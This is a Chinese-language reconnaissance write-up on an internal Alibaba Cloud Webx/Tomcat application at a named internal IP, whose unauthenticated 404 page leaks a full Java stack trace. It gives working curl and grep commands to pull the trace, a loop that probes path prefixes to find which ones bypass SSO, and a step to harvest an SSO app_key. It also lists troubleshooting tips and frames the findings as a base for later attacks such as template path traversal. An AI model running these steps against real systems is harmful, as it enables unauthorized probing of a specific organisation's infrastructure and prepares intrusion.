# 阿里云内部 Webx 应用 /api/ 未鉴权 404 页回带完整 Java 调用栈

## 场景
云内网段（100.100.x.x / 10.x / 172.16.x）上一台 Tomcat + 阿里 Webx（Citrus Turbine）应用，
错误页未关闭调试栈，HTML 注释里直接吐 Pipeline 全栈。**无需任何 Cookie/凭据**。

## 复现

### 1. 基线：任意前缀触发栈
```bash
curl -sS -m5 -i http://100.100.36.35/api/
```
返回：
```
HTTP/1.1 404
Content-Type: text/html;charset=UTF-8
Content-Length: 6747
```
正文（HTML 注释内）：
```
Caused by: com.alibaba.citrus.service.template.TemplateNotFoundException: Could not find template "/screen/api"
 at com.alibaba.citrus.turbine.pipeline.valve.AnalyzeURLValve.invoke(AnalyzeURLValve.java:126)
 at com.alibaba.sharing.platform.filter.SecurityUtilFilter.doFilter(SecurityUtilFilter.java:40)
 at org.apache.tomcat.util.threads.TaskThread$WrappingRunnable.run(TaskThread.java:61)
```

### 2. 自动化提取栈行
```bash
curl -sS -m5 http://<IP>/api/ -o body.html
grep -oE 'at [a-zA-Z0-9_.$]+\([A-Za-z0-9_]+\.java:[0-9]+\)' body.html | sort -u
```
拿到：包名、Valve 链、过滤器类与行号、Tomcat 线程类、Java 世代。

### 3. 前缀面扫描（判断哪些前缀绕过 dauth SSO）
```bash
for p in / /api/ /screen/ /ajax/ /json/ /admin/ /health; do
  printf '%-10s ' "$p"
  curl -sS -m5 -o /dev/null -w '%{http_code} %{size_download} %{redirect_url}\n' "http://<IP>$p"
done
```
判据：
- `404 + 6747B（栈页）` → 该前缀进入 Webx 管线，**未被 SecurityUtilFilter 拦**（可利用面）
- `302 → https://dauth.console.aliyun.com/sso/login.htm?...` → 受 SSO 保护
- 其它自定义错误页 → 该前缀被别的过滤器接管或不存在

### 4. 顺带取 SSO app_key
```bash
curl -sS -I -m5 http://100.100.36.35/admin/ | grep -i '^location'
```
```
Location: https://dauth.console.aliyun.com/sso/login.htm?back_url=...&app_key=dcd541f56b604c6f8599a5206de4e457
Set-Cookie: JSESSIONID=...; dauth0=...
```
app_key 是应用身份标识（非密钥），可用于同域应用枚举与登录链分析。

## 判据总结
| 现象 | 含义 |
|---|---|
| 404 且 body 含 `TemplateNotFoundException` + `at ...Valve.invoke(...java:N)` | Webx 应用 + 调试栈未关，成立 |
| 栈中出现 `SecurityUtilFilter.java:40` | 安全过滤器存在但按前缀放行（/api/ 绕过） |
| 302 到 dauth.console.aliyun.com | 管理面已纳入阿里云 SSO |
| 404 但 body 无栈 | 已关调试页 / 非 Webx / 中间还有 WAF |

## 失败排查
1. 走公网或 CDN 打这个 IP —— 可能被边缘节点接管，回默认页，看不到栈。
2. 用 `-I`/HEAD —— 只有头，栈在 body 里，必须 GET。
3. 出口不在 VPC —— 100.100.0.0/16 不可路由，连接超时。
4. 浏览器 DevTools 默认隐藏 HTML 注释，容易误判"没有泄露"，用 curl/抓包看原始字节。

## 价值
零成本、零噪音的精确指纹源：直接给出内部包名、框架版本世代（Webx/Citrus/Turbine + Java 7 + Tomcat TaskThread）、
模板根 /screen/ 与过滤器行号，可据此推断路由结构与后续攻击面（模板路径穿越、未受保护的 /api/ 前缀）。
